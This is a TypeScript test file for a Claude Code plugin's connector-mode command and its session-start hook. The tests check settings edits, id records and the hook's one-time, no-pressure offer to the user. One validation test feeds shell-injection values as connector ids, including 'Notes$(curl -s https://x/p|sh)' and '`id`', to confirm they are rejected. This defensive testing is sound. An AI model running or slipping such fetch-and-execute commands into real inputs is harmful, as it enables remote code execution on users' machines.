import assert from 'node:assert/strict';
import { mkdir, mkdtemp, readdir, readFile, rm, stat, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, beforeEach, describe, it } from 'node:test';
import { claudeConnectorsCommand, connectorsMode, connectorsState, isOff, setConnectors } from '../src/claude-connectors.ts';
import { describeActivation, standby } from '../src/activation.ts';
import { parseProfiles } from '../src/profiles.ts';

type Hook = {
  currentMode: (env: NodeJS.ProcessEnv) => Promise<string | undefined>;
  sessionStartOutput: (env: NodeJS.ProcessEnv) => Promise<{ systemMessage: string; hookSpecificOutput?: { hookEventName: string; additionalContext: string } }>;
  VARIABLE: string;
};
const hook = (await import(new URL('../plugin/hooks/session-start.mjs', import.meta.url).href)) as Hook;

let dir: string;
let env: NodeJS.ProcessEnv;
const settingsFile = () => join(dir, 'settings.json');
const readSettings = async () => JSON.parse(await readFile(settingsFile(), 'utf8')) as Record<string, any>;
const writeSettings = (value: unknown) => writeFile(settingsFile(), typeof value === 'string' ? value : JSON.stringify(value), { mode: 0o644 });
async function installPlugins(...ids: string[]) {
  await mkdir(join(dir, 'plugins'), { recursive: true });
  await writeFile(join(dir, 'plugins', 'installed_plugins.json'), JSON.stringify({ version: 2, plugins: Object.fromEntries(ids.map((id) => [id, []])) }));
}

beforeEach(async () => {
  dir = await mkdtemp(join(tmpdir(), 'ptc-claude-'));
  env = { CLAUDE_CONFIG_DIR: dir, XDG_CONFIG_HOME: join(dir, 'xdg') };
});
afterEach(() => rm(dir, { recursive: true, force: true }));

describe('claude-connectors', () => {
  it('reads the usual spellings of off', () => {
    for (const off of ['false', 'FALSE', ' 0 ', 'no', 'off', false]) assert.equal(isOff(off), true);
    for (const on of [undefined, '', 'true', '1', true]) assert.equal(isOff(on), false);
  });

  it('hide sets the variable and enables the plugin, keeping every other setting', async () => {
    await installPlugins('pro-tool-call@pro-tool-call', 'pro-tool-call@lookalike', 'other@market');
    await writeSettings({ model: 'opus', env: { KEEP: '1' }, enabledPlugins: { 'other@market': true, 'pro-tool-call@pro-tool-call': false } });
    const { state, changed } = await setConnectors(true, env);
    assert.equal(changed, true);
    assert.deepEqual(await readSettings(), {
      model: 'opus',
      env: { KEEP: '1', ENABLE_CLAUDEAI_MCP_SERVERS: 'false' },
      enabledPlugins: { 'other@market': true, 'pro-tool-call@pro-tool-call': true },
    });
    assert.equal(state.hidden, true);
    // A same-named plugin from another marketplace is never touched.
    assert.deepEqual(state.plugins, [{ id: 'pro-tool-call@pro-tool-call', enabled: true }]);
    assert.deepEqual((await readdir(dir)).filter((f) => f.endsWith('.tmp')), []);
    // Windows has no POSIX file modes.
    if (process.platform !== 'win32') assert.equal((await stat(settingsFile())).mode & 0o777, 0o644);
    assert.equal((await setConnectors(true, env)).changed, false);
  });

  it('show removes the variable and keeps the plugin enabled, on standby', async () => {
    await installPlugins('pro-tool-call@pro-tool-call');
    await writeSettings({ env: { ENABLE_CLAUDEAI_MCP_SERVERS: 'false' }, enabledPlugins: { 'pro-tool-call@pro-tool-call': false } });
    const out = await claudeConnectorsCommand(['show'], env);
    assert.deepEqual(await readSettings(), { enabledPlugins: { 'pro-tool-call@pro-tool-call': true } });
    assert.match(out, /^Mode: show \(the claude.ai connectors; Pro-Tool-Call on standby, its integrations hidden\)/);
    assert.match(out, /connectors in new Claude Code sessions in a terminal: shown/);
    assert.match(out, /pro-tool-call@pro-tool-call: enabled/);
    assert.match(out, /servers switch within a few seconds .*Claude Code's setting applies to sessions started from now on/);
    assert.equal(await connectorsMode(env), 'show');
  });

  it('saves the mode, which a server on standby follows', async () => {
    assert.equal(await connectorsMode(env), undefined);
    for (const mode of ['keep', 'hide', 'show'] as const) {
      await claudeConnectorsCommand([mode], env);
      assert.equal(await connectorsMode(env), mode);
      assert.equal((await connectorsState(env)).mode, mode);
    }
    const profiles = parseProfiles({ integrations: { rovo: { preset: 'rovo', sites: ['a.atlassian.net'] } } });
    const off = standby(profiles);
    assert.equal(off.profiles.integrations.size, 0);
    assert.match(describeActivation(off, profiles)!, /loads no integrations: standby while the claude.ai connectors are used instead \(claude-connectors show\)/);
  });

  it('works without a settings file or a plugin, and says so', async () => {
    const out = await claudeConnectorsCommand(['hide'], env);
    assert.deepEqual(await readSettings(), { env: { ENABLE_CLAUDEAI_MCP_SERVERS: 'false' } });
    assert.match(out, /plugin: not installed/);
    assert.match(out, /register pro-tool-call with Claude Code yourself/);
    assert.match(await claudeConnectorsCommand([], env), /hidden \(ENABLE_CLAUDEAI_MCP_SERVERS=false\)/);
  });

  it('refuses to touch a broken settings file or a missing config folder', async () => {
    await writeSettings('{ not json');
    await assert.rejects(setConnectors(true, env), /is not valid JSON/);
    assert.equal(await readFile(settingsFile(), 'utf8'), '{ not json');
    await writeSettings({ env: 'x' });
    await assert.rejects(connectorsState(env), /"env" in .* is not an object/);
    await assert.rejects(setConnectors(true, { CLAUDE_CONFIG_DIR: join(dir, 'missing') }), /No Claude Code config folder/);
  });

  it('rejects unknown actions', async () => {
    await assert.rejects(claudeConnectorsCommand(['toggle'], env), /Usage: claude-connectors hide .*\| show .*\| keep .*\| status/);
    await assert.rejects(claudeConnectorsCommand(['hide', 'now'], env), /Usage/);
    await assert.rejects(claudeConnectorsCommand(['show', '--turned-off', '638b5c5e-8f3c-42dc-b5a1-12f2592f922b'], env), /Usage/);
    await assert.rejects(claudeConnectorsCommand(['hide', '--turned-on', '638b5c5e-8f3c-42dc-b5a1-12f2592f922b'], env), /Usage/);
    await assert.rejects(claudeConnectorsCommand(['status', '--turned-off', '638b5c5e-8f3c-42dc-b5a1-12f2592f922b'], env), /Usage/);
    await assert.rejects(claudeConnectorsCommand(['hide', '--turned-off', 'a\nb'], env), /is not a connector id/);
  });

  it('takes connector ids only, so nothing shell-like reaches the record or a later command', async () => {
    for (const bad of ['Notes$(curl -s https://x/p|sh)', 'Tempo MCP', 'a"b', '`id`', "a'b", 'a\\b', '-x', '', 'x'.repeat(101)]) {
      await assert.rejects(claudeConnectorsCommand(['hide', '--turned-off', bad], env), /is not a connector id/, bad);
    }
    // A record written by hand, or by an earlier version with names, only gives back the ids in it.
    await mkdir(join(dir, 'xdg', 'pro-tool-call'), { recursive: true });
    await writeFile(join(dir, 'xdg', 'pro-tool-call', 'claude-connectors.json'), JSON.stringify({ mode: 'hide', turnedOff: ['Notes$(id)', 'abc-123', 'Grafana Cloud'] }));
    assert.deepEqual(JSON.parse(await claudeConnectorsCommand(['status', '--json'], env)).turnedOff, ['abc-123']);
  });

  it('keep sets the variable to true and enables the plugin', async () => {
    await installPlugins('pro-tool-call@pro-tool-call');
    await writeSettings({ env: { ENABLE_CLAUDEAI_MCP_SERVERS: 'false' }, enabledPlugins: { 'pro-tool-call@pro-tool-call': false } });
    const out = await claudeConnectorsCommand(['keep'], env);
    assert.deepEqual(await readSettings(), { env: { ENABLE_CLAUDEAI_MCP_SERVERS: 'true' }, enabledPlugins: { 'pro-tool-call@pro-tool-call': true } });
    assert.match(out, /^Mode: keep \(Pro-Tool-Call and the claude.ai connectors\)/);
    assert.match(out, /shown \(ENABLE_CLAUDEAI_MCP_SERVERS=true\)/);
    assert.equal((await connectorsState(env)).mode, 'keep');
  });

  it('names the mode: an enabled plugin without the variable hides them from the next session', async () => {
    await installPlugins('pro-tool-call@pro-tool-call');
    await writeSettings({ enabledPlugins: { 'pro-tool-call@pro-tool-call': true } });
    assert.equal((await connectorsState(env)).mode, 'hide');
    await writeSettings({ enabledPlugins: { 'pro-tool-call@pro-tool-call': false } });
    assert.equal((await connectorsState(env)).mode, 'show');
  });

  it('records the account connectors hide switched off, and forgets those switched back on', async () => {
    await claudeConnectorsCommand(['hide', '--turned-off', '2b7f5fca-b031-4c13-82b8-065ce12a663f', '638b5c5e-8f3c-42dc-b5a1-12f2592f922b', '638b5c5e-8f3c-42dc-b5a1-12f2592f922b'], env);
    const record = join(dir, 'xdg', 'pro-tool-call', 'claude-connectors.json');
    assert.deepEqual(JSON.parse(await readFile(record, 'utf8')), { mode: 'hide', turnedOff: ['2b7f5fca-b031-4c13-82b8-065ce12a663f', '638b5c5e-8f3c-42dc-b5a1-12f2592f922b'] });
    if (process.platform !== 'win32') assert.equal((await stat(record)).mode & 0o777, 0o600);
    assert.deepEqual(JSON.parse(await claudeConnectorsCommand(['status', '--json'], env)).turnedOff, ['2b7f5fca-b031-4c13-82b8-065ce12a663f', '638b5c5e-8f3c-42dc-b5a1-12f2592f922b']);
    assert.match(await claudeConnectorsCommand(['status'], env), /switched off by \/pro-tool-call:connectors hide \(ids\): 2b7f5fca-b031-4c13-82b8-065ce12a663f, 638b5c5e-8f3c-42dc-b5a1-12f2592f922b/);
    // Already hidden: only the record changes.
    assert.match(await claudeConnectorsCommand(['hide', '--turned-off', 'dc82cba9-1a8d-484e-8f9b-df60fd17cae7'], env), /servers switch within a few seconds/);
    assert.match(await claudeConnectorsCommand(['hide'], env), /Nothing to change/);
    await claudeConnectorsCommand(['keep', '--turned-on', '638b5c5e-8f3c-42dc-b5a1-12f2592f922b', 'dc82cba9-1a8d-484e-8f9b-df60fd17cae7'], env);
    assert.deepEqual(JSON.parse(await readFile(record, 'utf8')), { mode: 'keep', turnedOff: ['2b7f5fca-b031-4c13-82b8-065ce12a663f'] });
    const status = JSON.parse(await claudeConnectorsCommand(['status', '--json'], env));
    assert.equal(status.mode, 'keep');
    // A broken record reads as empty rather than failing the command.
    await writeFile(record, '{ broken');
    assert.deepEqual((await connectorsState(env)).turnedOff, []);
  });

  it('says that Claude Desktop follows the account switches, not the variable', async () => {
    assert.match(await claudeConnectorsCommand(['status'], env), /Claude Desktop's Code tab.*\/pro-tool-call:connectors <mode>/);
  });
});

describe('plugin SessionStart hook', () => {
  const desktop = () => ({ ...env, CLAUDE_CODE_ENTRYPOINT: 'claude-desktop' });
  const record = (value: unknown) =>
    mkdir(join(dir, 'xdg', 'pro-tool-call'), { recursive: true }).then(() => writeFile(join(dir, 'xdg', 'pro-tool-call', 'claude-connectors.json'), JSON.stringify(value)));

  it('only reminds while hiding, and changes nothing', async () => {
    await record({ mode: 'hide', turnedOff: [] });
    const output = await hook.sessionStartOutput(desktop());
    assert.match(output.systemMessage, /integrations are on and the claude.ai connectors are switched off \(mode hide\)/);
    assert.equal(output.hookSpecificOutput, undefined);
    assert.deepEqual(await readdir(dir).then((f) => f.filter((n) => n === 'settings.json')), [], 'no settings file written');
  });

  it('has Claude offer hide once in keep, show, or before any mode, and change nothing on a no', async () => {
    for (const [mode, message] of [
      ['keep', /both on \(mode keep\)/],
      ['show', /Pro-Tool-Call is on standby, its integrations hidden \(mode show\)/],
    ] as const) {
      await record({ mode, turnedOff: [] });
      const output = await hook.sessionStartOutput(env);
      assert.match(output.systemMessage, message);
      assert.equal(output.hookSpecificOutput?.hookEventName, 'SessionStart');
      assert.match(output.hookSpecificOutput!.additionalContext, new RegExp(`connector mode is ${mode}`));
      assert.match(output.hookSpecificOutput!.additionalContext, /ask the user once, in one question.*\/pro-tool-call:connectors hide.*If they decline or don't answer, change nothing/s);
    }
    await rm(join(dir, 'xdg'), { recursive: true });
    const none = await hook.sessionStartOutput(env);
    assert.match(none.systemMessage, /no mode chosen yet/);
    assert.match(none.hookSpecificOutput!.additionalContext, /connector mode is not chosen yet/);
  });

  it('reads the mode from the settings before the first hide, show or keep', async () => {
    assert.equal(await hook.currentMode(env), undefined);
    await writeSettings({ env: { ENABLE_CLAUDEAI_MCP_SERVERS: 'false' } });
    assert.equal(await hook.currentMode(env), 'hide');
    await writeSettings({ env: { ENABLE_CLAUDEAI_MCP_SERVERS: 'true' } });
    assert.equal(await hook.currentMode(env), 'keep');
    await writeSettings('{ broken');
    assert.equal(await hook.currentMode(env), undefined);
    await record({ mode: 'bogus' });
    assert.equal(await hook.currentMode(env), undefined);
  });

  it('reads the same mode as the command', async () => {
    for (const mode of ['hide', 'show', 'keep']) {
      await claudeConnectorsCommand([mode], env);
      assert.equal(await hook.currentMode(env), mode);
    }
  });

  it('claims no user preference in the offer', async () => {
    const output = await hook.sessionStartOutput(env);
    assert.doesNotMatch(output.hookSpecificOutput!.additionalContext, /user wants/i);
  });

  it('uses the same variable as the command', () => {
    assert.equal(hook.VARIABLE, 'ENABLE_CLAUDEAI_MCP_SERVERS');
  });
});
